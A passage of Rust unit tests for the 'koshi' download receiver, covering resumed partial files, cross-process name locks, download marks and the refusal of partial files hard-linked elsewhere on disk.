}

#[test]
fn a_requested_download_restarts_a_partial_file_whose_bytes_differ() {
    let (_session_directory, dump_path) = create_session_report(b"abcdef");
    let download_directory = tempfile::tempdir().expect("a download folder");
    std::fs::write(
        download_directory.path().join(".report.pdf.koshi-partial"),
        b"xyz",
    )
    .expect("a partial file");
    let (_lock_directory, name_lock_file) = open_test_name_lock_file();
    let mut download_receiving = DownloadReceiving::for_requested_download(
        download_directory.path().to_path_buf(),
        false,
        name_lock_file,
    );

    let (receive_result, _) = run_requested_download(
        &mut download_receiving,
        &["report.pdf".to_string()],
        vec![dump_path],
    );

    assert_eq!(receive_result, Ok(vec!["report.pdf".to_string()]));
    assert_eq!(
        std::fs::read(download_directory.path().join("report.pdf")).expect("the copy"),
        b"abcdef"
    );
}

/// The variable that names the lock file the helper process locks in.
const LOCK_PATH_VARIABLE: &str = "KOSHI_TEST_DOWNLOAD_LOCK_PATH";

/// The variable that names the download folder of the helper process.
const DOWNLOAD_DIRECTORY_VARIABLE: &str = "KOSHI_TEST_DOWNLOAD_DIRECTORY";

/// The text the helper process prints once it holds the name. The test
/// harness may print the test's name before it on the same line.
const LOCKED_MARKER: &str = "download name locked";

/// Run in a child process by
/// `a_requested_download_refuses_a_name_another_run_holds_until_that_run_ends`:
/// hold `report.pdf` in the folder and the lock file the variables name,
/// print [`LOCKED_MARKER`], and keep the lock until standard input closes.
#[test]
#[ignore = "runs only as the child process of another test"]
fn hold_the_report_name_for_the_parent_process() {
    let lock_path = std::env::var_os(LOCK_PATH_VARIABLE).expect("the lock path variable");
    let download_directory =
        PathBuf::from(std::env::var_os(DOWNLOAD_DIRECTORY_VARIABLE).expect("the folder variable"));
    let mut download_receiving = DownloadReceiving::for_requested_download(
        download_directory.clone(),
        false,
        NameLockFile::open(Path::new(&lock_path)).expect("the lock file"),
    );
    download_receiving
        .lock_saved_names(&download_directory, ["report.pdf"])
        .expect("the name lock");
    println!("{LOCKED_MARKER}");
    let mut standard_input_bytes = Vec::new();
    std::io::Read::read_to_end(&mut std::io::stdin(), &mut standard_input_bytes)
        .expect("read standard input");
}

#[test]
fn a_requested_download_refuses_a_name_another_run_holds_until_that_run_ends() {
    let download_directory = tempfile::tempdir().expect("a download folder");
    let partial_path = download_directory.path().join(".report.pdf.koshi-partial");
    std::fs::write(&partial_path, b"abc").expect("a partial file");
    let lock_directory = tempfile::tempdir().expect("a lock folder");
    let lock_path = lock_directory.path().join("download-names.lock");
    let mut holder_process =
        std::process::Command::new(std::env::current_exe().expect("this test binary"))
            .args([
                "--ignored",
                "--exact",
                "download_receiver::tests::hold_the_report_name_for_the_parent_process",
                "--nocapture",
                "--test-threads=1",
            ])
            .env(LOCK_PATH_VARIABLE, &lock_path)
            .env(DOWNLOAD_DIRECTORY_VARIABLE, download_directory.path())
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .spawn()
            .expect("start the holder process");
    let holder_output =
        std::io::BufReader::new(holder_process.stdout.take().expect("the output pipe"));
    let mut holder_lines = std::io::BufRead::lines(holder_output);
    while !holder_lines
        .next()
        .expect("the holder prints its marker")
        .expect("a line")
        .ends_with(LOCKED_MARKER)
    {}
    let mut download_receiving = DownloadReceiving::for_requested_download(
        download_directory.path().to_path_buf(),
        false,
        NameLockFile::open(&lock_path).expect("the lock file"),
    );

    let (_session_directory, report_path) = create_session_report(b"abcdef");
    let remote_paths = [report_path.display().to_string()];

    let (receive_result, _) = run_requested_download(
        &mut download_receiving,
        &remote_paths,
        vec![report_path.clone()],
    );

    let refusal = receive_result.expect_err("another run holds report.pdf");
    assert_eq!(
        refusal,
        DownloadReceiveError::PartialLocked {
            partial_path: partial_path.display().to_string()
        }
    );
    assert_eq!(
        refusal.to_string(),
        format!(
            "{} is being written by another koshi download",
            partial_path.display()
        )
    );
    drop(holder_process.stdin.take());
    assert!(holder_process.wait().expect("the holder ends").success());
    let (receive_result, session_side) =
        run_requested_download(&mut download_receiving, &remote_paths, vec![report_path]);
    assert_eq!(receive_result, Ok(vec!["report.pdf".to_string()]));
    assert_eq!(
        session_side.held_prefixes,
        Some(vec![build_test_held_prefix(0, b"abc")])
    );
}

#[test]
fn a_requested_download_refuses_an_entry_named_like_the_partial_copy_of_another() {
    let session_directory = tempfile::tempdir().expect("a session folder");
    let partial_named_path = session_directory.path().join(".a.koshi-partial");
    let plain_path = session_directory.path().join("a");
    std::fs::write(&partial_named_path, b"one").expect("a file");
    std::fs::write(&plain_path, b"two").expect("a file");
    let download_directory = tempfile::tempdir().expect("a download folder");
    let (_lock_directory, name_lock_file) = open_test_name_lock_file();
    let mut download_receiving = DownloadReceiving::for_requested_download(
        download_directory.path().to_path_buf(),
        true,
        name_lock_file,
    );

    let (receive_result, _) = run_requested_download(
        &mut download_receiving,
        &[".a.koshi-partial".to_string(), "a".to_string()],
        vec![partial_named_path, plain_path],
    );

    let refusal = DownloadReceiveError::NameOfPartialEntry {
        entry_name: ".a.koshi-partial".to_string(),
        owner_name: "a".to_string(),
    };
    assert_eq!(receive_result, Err(refusal.clone()));
    assert_eq!(
        refusal.to_string(),
        ".a.koshi-partial is the name koshi gives the copy of a while it downloads. Download them in two runs."
    );
    assert_eq!(
        std::fs::read_dir(download_directory.path())
            .expect("the folder")
            .count(),
        0
    );
}

#[test]
fn find_name_of_partial_entry_matches_partial_and_replaced_names_without_regard_to_case() {
    assert_eq!(
        find_name_of_partial_entry(&[".A.KOSHI-PARTIAL", "a"]),
        Some((".A.KOSHI-PARTIAL", "a"))
    );
    assert_eq!(
        find_name_of_partial_entry(&["b", ".b.koshi-replaced"]),
        Some((".b.koshi-replaced", "b"))
    );
    assert_eq!(find_name_of_partial_entry(&["a", "b"]), None);
    assert_eq!(find_name_of_partial_entry(&[".a.koshi-partial"]), None);
}

#[test]
fn a_resumed_partial_folder_drops_what_the_download_does_not_name() {
    let session_directory = tempfile::tempdir().expect("a session folder");
    let photos_path = session_directory.path().join("photos");
    std::fs::create_dir(&photos_path).expect("a folder");
    std::fs::write(photos_path.join("a.txt"), b"aaaa").expect("a file");
    let download_directory = tempfile::tempdir().expect("a download folder");
    let partial_root = download_directory.path().join(".photos.koshi-partial");
    std::fs::create_dir_all(partial_root.join("gone")).expect("a stale folder");
    std::fs::write(partial_root.join("a.txt"), b"aa").expect("a matching prefix");
    std::fs::write(partial_root.join("stale.txt"), b"s").expect("a stale file");
    let (_lock_directory, name_lock_file) = open_test_name_lock_file();
    let mut download_receiving = DownloadReceiving::for_requested_download(
        download_directory.path().to_path_buf(),
        false,
        name_lock_file,
    );

    let (receive_result, session_side) = run_requested_download(
        &mut download_receiving,
        &["photos".to_string()],
        vec![photos_path],
    );

    assert_eq!(receive_result, Ok(vec!["photos".to_string()]));
    assert_eq!(
        session_side.held_prefixes,
        Some(vec![build_test_held_prefix(1, b"aa")])
    );
    let saved_folder = download_directory.path().join("photos");
    assert_eq!(list_directory_names(&saved_folder), ["a.txt"]);
    assert_eq!(
        std::fs::read(saved_folder.join("a.txt")).expect("a"),
        b"aaaa"
    );
    assert_eq!(list_directory_names(download_directory.path()), ["photos"]);
}

#[test]
fn a_requested_download_resumes_the_partial_files_of_two_entries_of_one_name() {
    let session_directory = tempfile::tempdir().expect("a session folder");
    std::fs::create_dir_all(session_directory.path().join("a")).expect("folder a");
    std::fs::create_dir_all(session_directory.path().join("b")).expect("folder b");
    let first_path = session_directory.path().join("a/report.pdf");
    let second_path = session_directory.path().join("b/report.pdf");
    std::fs::write(&first_path, b"abcdef").expect("the first report");
    std::fs::write(&second_path, b"uvwxyz").expect("the second report");
    let source_paths = vec![first_path, second_path];
    let listed_names: Vec<String> = build_transfer_inventory(
        &source_paths,
        &AtomicBool::new(false),
        &WorkProgress::default(),
    )
    .expect("the reports walk")
    .list_transfer_entries()
    .iter()
    .map(|transfer_entry| transfer_entry.relative_path.clone())
    .collect();
    assert_eq!(listed_names, ["report.pdf", "report (2).pdf"]);
    let download_directory = tempfile::tempdir().expect("a download folder");
    std::fs::write(
        download_directory.path().join(".report.pdf.koshi-partial"),
        b"ab",
    )
    .expect("the first partial file");
    std::fs::write(
        download_directory
            .path()
            .join(".report (2).pdf.koshi-partial"),
        b"uvw",
    )
    .expect("the second partial file");
    let (_lock_directory, name_lock_file) = open_test_name_lock_file();
    let mut download_receiving = DownloadReceiving::for_requested_download(
        download_directory.path().to_path_buf(),
        false,
        name_lock_file,
    );
    let remote_paths: Vec<String> = source_paths
        .iter()
        .map(|source_path| source_path.display().to_string())
        .collect();

    let (receive_result, session_side) =
        run_requested_download(&mut download_receiving, &remote_paths, source_paths);

    assert_eq!(
        receive_result,
        Ok(vec!["report.pdf".to_string(), "report (2).pdf".to_string()])
    );
    assert_eq!(
        session_side.held_prefixes,
        Some(vec![
            build_test_held_prefix(0, b"ab"),
            build_test_held_prefix(1, b"uvw")
        ])
    );
    assert_eq!(
        std::fs::read(download_directory.path().join("report.pdf")).expect("the first copy"),
        b"abcdef"
    );
    assert_eq!(
        std::fs::read(download_directory.path().join("report (2).pdf")).expect("the second copy"),
        b"uvwxyz"
    );
    assert_eq!(
        list_directory_names(download_directory.path()),
        ["report (2).pdf", "report.pdf"]
    );
}

#[test]
fn a_retried_requested_download_restarts_a_partial_file_whose_bytes_changed_after_its_first_attempt(
) {
    let (_session_directory, report_path) = create_session_report(b"abcdef");
    let download_directory = tempfile::tempdir().expect("a download folder");
    let partial_path = download_directory.path().join(".report.pdf.koshi-partial");
    std::fs::write(&partial_path, b"abc").expect("a partial file");
    let (_lock_directory, name_lock_file) = open_test_name_lock_file();
    let mut download_receiving = DownloadReceiving::for_requested_download(
        download_directory.path().to_path_buf(),
        false,
        name_lock_file,
    );
    let remote_paths = [report_path.display().to_string()];
    let report_entries = build_transfer_inventory(
        std::slice::from_ref(&report_path),
        &AtomicBool::new(false),
        &WorkProgress::default(),
    )
    .expect("the report walks")
    .list_transfer_entries()
    .to_vec();
    let (viewer_connection, mut session_connection) = connect_test_socket_pair();
    let session_thread = std::thread::spawn(move || {
        let _: IncomingRequest = session_connection.recv().expect("read the RequestDownload");
        session_connection
            .send(&IpcResponse {
                request_id: Some(2),
                answer_result: IpcResult::DownloadListed {
                    transfer_entries: report_entries,
                    session_os_family: OsFamily::get_own(),
                },
            })
            .expect("answer");
        let held_prefixes_frame: TransferReceiverFrame =
            session_connection.recv().expect("the held prefixes");
        held_prefixes_frame
    });
    let (mut frame_reader, frame_writer) = viewer_connection.split();
    let first_result = receive_requested_download(
        &mut frame_reader,
        frame_writer,
        build_download_id(),
        &remote_paths,
        &mut download_receiving,
        None,
        |_| {},
    );
    let first_held_prefixes_frame = session_thread.join().expect("the first session ends");
    drop(frame_reader);
    std::fs::write(&partial_path, b"xyz").expect("the partial file changes");

    let (second_result, session_side) =
        run_requested_download(&mut download_receiving, &remote_paths, vec![report_path]);

    assert_eq!(first_result, Err(DownloadReceiveError::LinkEnded));
    assert_eq!(
        first_held_prefixes_frame,
        TransferReceiverFrame::HeldPrefixes {
            held_prefixes: vec![build_test_held_prefix(0, b"abc")]
        }
    );
    assert_eq!(second_result, Ok(vec!["report.pdf".to_string()]));
    assert_eq!(
        session_side.held_prefixes,
        Some(vec![build_test_held_prefix(0, b"abc")])
    );
    assert_eq!(
        std::fs::read(download_directory.path().join("report.pdf")).expect("the copy"),
        b"abcdef"
    );
}

#[test]
fn a_requested_download_that_fails_its_check_sends_no_held_prefixes() {
    let (_session_directory, report_path) = create_session_report(b"abc");
    let parent_directory = tempfile::tempdir().expect("a parent folder");
    let missing_directory = parent_directory.path().join("usb");
    let (_lock_directory, name_lock_file) = open_test_name_lock_file();
    let mut download_receiving =
        DownloadReceiving::for_requested_download(missing_directory.clone(), false, name_lock_file);

    let (receive_result, session_side) = run_requested_download(
        &mut download_receiving,
        &[report_path.display().to_string()],
        vec![report_path],
    );

    assert_eq!(
        receive_result,
        Err(DownloadReceiveError::Failed {
            transfer_failure: TransferFailure::DownloadFolderMissing {
                folder_path: missing_directory.display().to_string(),
            }
        })
    );
    assert_eq!(session_side.held_prefixes, None);
}

#[test]
fn a_requested_download_naming_a_link_timeout_writes_keepalive_frames_after_its_request_and_reads_past_the_sessions(
) {
    let (_session_folder, report_path) = create_session_report(b"report");
    let download_directory = tempfile::tempdir().expect("a download folder");
    let (_lock_directory, name_lock_file) = open_test_name_lock_file();
    let mut download_receiving = DownloadReceiving::for_requested_download(
        download_directory.path().to_path_buf(),
        false,
        name_lock_file,
    );
    let (viewer_connection, session_connection) = connect_test_socket_pair();
    let session_report_path = report_path.clone();
    let session_thread = std::thread::spawn(move || {
        let session_read_closer = session_connection
            .create_read_closer()
            .expect("take the read direction");
        let (mut session_reader, mut session_writer) = session_connection.split();
        session_reader.set_deadline(Some(Instant::now() + Duration::from_secs(10)));
        let download_request: IncomingRequest = session_reader.recv().expect("read the request");
        let viewer_frame_while_waiting = session_reader
            .recv_message_or_binary::<TransferReceiverFrame>()
            .expect("read the viewer's next frame");
        session_reader.skip_keepalive_frames(&WorkProgress::default());
        let transfer_inventory = build_transfer_inventory(
            &[session_report_path],
            &AtomicBool::new(false),
            &WorkProgress::default(),
        )
        .expect("the files walk");
        session_writer
            .send_binary(&[])
            .expect("send a keepalive frame");
        session_writer
            .send(&IpcResponse {
                request_id: Some(2),
                answer_result: IpcResult::DownloadListed {
                    transfer_entries: transfer_inventory.list_transfer_entries().to_vec(),
                    session_os_family: OsFamily::get_own(),
                },
            })
            .expect("answer the request");
        let held_prefixes_frame: TransferReceiverFrame =
            session_reader.recv().expect("read the held prefixes");
        session_writer
            .send_binary(&[])
            .expect("send a keepalive frame");
        session_writer
            .send(&TransferSenderFrame::HeldBytesAccepted {
                held_byte_count_by_entry: vec![0],
            })
            .expect("accept the held bytes");
        session_writer
            .send_binary(&[])
            .expect("send a keepalive frame");
        let send_result = send_transfer_files(
            &mut session_reader,
            &mut session_writer,
            &transfer_inventory,
            vec![0],
            &AtomicBool::new(false),
            &|| session_read_closer.close(),
            &WorkProgress::default(),
            |_| {},
        );
        (
            download_request,
            viewer_frame_while_waiting,
            held_prefixes_frame,
            send_result,
        )
    });
    let (mut frame_reader, frame_writer) = viewer_connection.split();

    let receive_result = receive_requested_download(
        &mut frame_reader,
        frame_writer,
        build_download_id(),
        &[report_path.display().to_string()],
        &mut download_receiving,
        Some(1000),
        |_| {},
    );
    drop(frame_reader);
    let (download_request, viewer_frame_while_waiting, held_prefixes_frame, send_result) =
        session_thread.join().expect("the session ends");

    assert_eq!(receive_result, Ok(vec!["report.pdf".to_string()]));
    let MaybeKnown::Known(request_kind) = download_request.request_kind else {
        panic!("a known request");
    };
    assert_eq!(
        request_kind,
        IpcRequestKind::RequestDownload {
            download_id: build_download_id(),
            remote_paths: vec![report_path.display().to_string()],
            link_timeout_ms: Some(1000),
        }
    );
    assert_eq!(
        viewer_frame_while_waiting,
        ReceivedFrame::Binary(Vec::new())
    );
    assert_eq!(
        held_prefixes_frame,
        TransferReceiverFrame::HeldPrefixes {
            held_prefixes: Vec::new(),
        }
    );
    assert_eq!(
        send_result,
        Ok(FinishedTransfer::Download {
            saved_names: vec!["report.pdf".to_string()],
        })
    );
    assert_eq!(
        std::fs::read(download_directory.path().join("report.pdf")).expect("the saved file"),
        b"report"
    );
}

#[test]
fn every_file_and_folder_an_offered_download_saves_carries_the_download_mark() {
    let session_directory = tempfile::tempdir().expect("a session folder");
    let photos_path = session_directory.path().join("photos");
    std::fs::create_dir_all(photos_path.join("trip")).expect("the folders");
    std::fs::write(photos_path.join("a.txt"), b"aa").expect("a file");
    std::fs::write(photos_path.join("trip/b.txt"), b"bbb").expect("a nested file");
    let download_directory = tempfile::tempdir().expect("a download folder");
    let own_file_path = download_directory.path().join("notes.txt");
    std::fs::write(&own_file_path, b"mine").expect("a file of this machine");
    #[cfg(unix)]
    std::fs::set_permissions(
        &own_file_path,
        std::os::unix::fs::PermissionsExt::from_mode(0o644),
    )
    .expect("a mode a download never gives");
    let mut download_receiving = DownloadReceiving::for_offered_download(
        Some(download_directory.path().to_path_buf()),
        build_download_id(),
    );

    let (receive_result, _) =
        run_offered_download(&mut download_receiving, vec![photos_path], None);

    assert_eq!(receive_result, Ok(vec!["photos".to_string()]));
    let saved_folder = download_directory.path().join("photos");
    for saved_entry_path in [
        saved_folder.clone(),
        saved_folder.join("a.txt"),
        saved_folder.join("trip"),
        saved_folder.join("trip/b.txt"),
    ] {
        assert!(
            has_download_mark(&saved_entry_path),
            "{} carries the download mark",
            saved_entry_path.display()
        );
    }
    assert!(!has_download_mark(&own_file_path));
}

#[test]
fn a_requested_download_marks_the_partial_entries_an_earlier_build_left() {
    let session_directory = tempfile::tempdir().expect("a session folder");
    let photos_path = session_directory.path().join("photos");
    std::fs::create_dir(&photos_path).expect("a folder");
    std::fs::write(photos_path.join("a.txt"), b"aaaa").expect("a file");
    let download_directory = tempfile::tempdir().expect("a download folder");
    let partial_root = download_directory.path().join(".photos.koshi-partial");
    std::fs::create_dir(&partial_root).expect("a partial folder with no mark");
    std::fs::write(partial_root.join("a.txt"), b"aa").expect("a partial file with no mark");
    let (_lock_directory, name_lock_file) = open_test_name_lock_file();
    let mut download_receiving = DownloadReceiving::for_requested_download(
        download_directory.path().to_path_buf(),
        false,
        name_lock_file,
    );

    let (receive_result, session_side) = run_requested_download(
        &mut download_receiving,
        &["photos".to_string()],
        vec![photos_path],
    );

    assert_eq!(receive_result, Ok(vec!["photos".to_string()]));
    assert_eq!(
        session_side.held_prefixes,
        Some(vec![build_test_held_prefix(1, b"aa")])
    );
    let saved_folder = download_directory.path().join("photos");
    assert_eq!(
        std::fs::read(saved_folder.join("a.txt")).expect("a"),
        b"aaaa"
    );
    assert!(has_download_mark(&saved_folder));
    assert!(has_download_mark(&saved_folder.join("a.txt")));
}

#[cfg(windows)]
#[test]
fn a_partial_folder_that_refuses_the_download_mark_is_saved_without_it() {
    let session_directory = tempfile::tempdir().expect("a session folder");
    let photos_path = session_directory.path().join("photos");
    std::fs::create_dir(&photos_path).expect("a folder");
    std::fs::write(photos_path.join("a.txt"), b"aaaa").expect("a file");
    let download_directory = tempfile::tempdir().expect("a download folder");
    let partial_root = download_directory.path().join(".photos.koshi-partial");
    std::fs::create_dir(&partial_root).expect("a partial folder");
    let mut partial_permissions = std::fs::metadata(&partial_root)
        .expect("the partial folder")
        .permissions();
    partial_permissions.set_readonly(true);
    std::fs::set_permissions(&partial_root, partial_permissions).expect("make it read-only");
    let (_lock_directory, name_lock_file) = open_test_name_lock_file();
    let mut download_receiving = DownloadReceiving::for_requested_download(
        download_directory.path().to_path_buf(),
        false,
        name_lock_file,
    );

    let (receive_result, session_side) = run_requested_download(
        &mut download_receiving,
        &["photos".to_string()],
        vec![photos_path],
    );

    assert_eq!(receive_result, Ok(vec!["photos".to_string()]));
    assert_eq!(
        session_side.send_result,
        Some(Ok(FinishedTransfer::Download {
            saved_names: vec!["photos".to_string()]
        }))
    );
    let saved_folder = download_directory.path().join("photos");
    assert_eq!(
        std::fs::read(saved_folder.join("a.txt")).expect("a"),
        b"aaaa"
    );
    assert!(!has_download_mark(&saved_folder));
    assert!(has_download_mark(&saved_folder.join("a.txt")));
    assert_eq!(list_directory_names(download_directory.path()), ["photos"]);
}

#[cfg(unix)]
#[test]
fn a_requested_download_refuses_a_file_under_a_partial_folder_with_another_name_on_the_disk() {
    let session_directory = tempfile::tempdir().expect("a session folder");
    let docs_path = session_directory.path().join("docs");
    std::fs::create_dir(&docs_path).expect("a folder");
    std::fs::write(docs_path.join("notes.txt"), b"new notes").expect("a file");
    let download_directory = tempfile::tempdir().expect("a download folder");
    let other_file_path = download_directory.path().join("kept.txt");
    std::fs::write(&other_file_path, b"keep me").expect("a file to keep");
    let partial_root = download_directory.path().join(".docs.koshi-partial");
    std::fs::create_dir(&partial_root).expect("a partial folder");
    let partial_file_path = partial_root.join("notes.txt");
    std::fs::hard_link(&other_file_path, &partial_file_path).expect("a second name");
    let (_lock_directory, name_lock_file) = open_test_name_lock_file();
    let mut download_receiving = DownloadReceiving::for_requested_download(
        download_directory.path().to_path_buf(),
        false,
        name_lock_file,
    );

    let (receive_result, _) = run_requested_download(
        &mut download_receiving,
        &["docs".to_string()],
        vec![docs_path],
    );

    assert_eq!(
        receive_result,
        Err(DownloadReceiveError::PartialLinkedElsewhere {
            partial_path: partial_file_path.display().to_string(),
        })
    );
    assert_eq!(
        std::fs::read(&other_file_path).expect("the kept file reads"),
        b"keep me"
    );
}
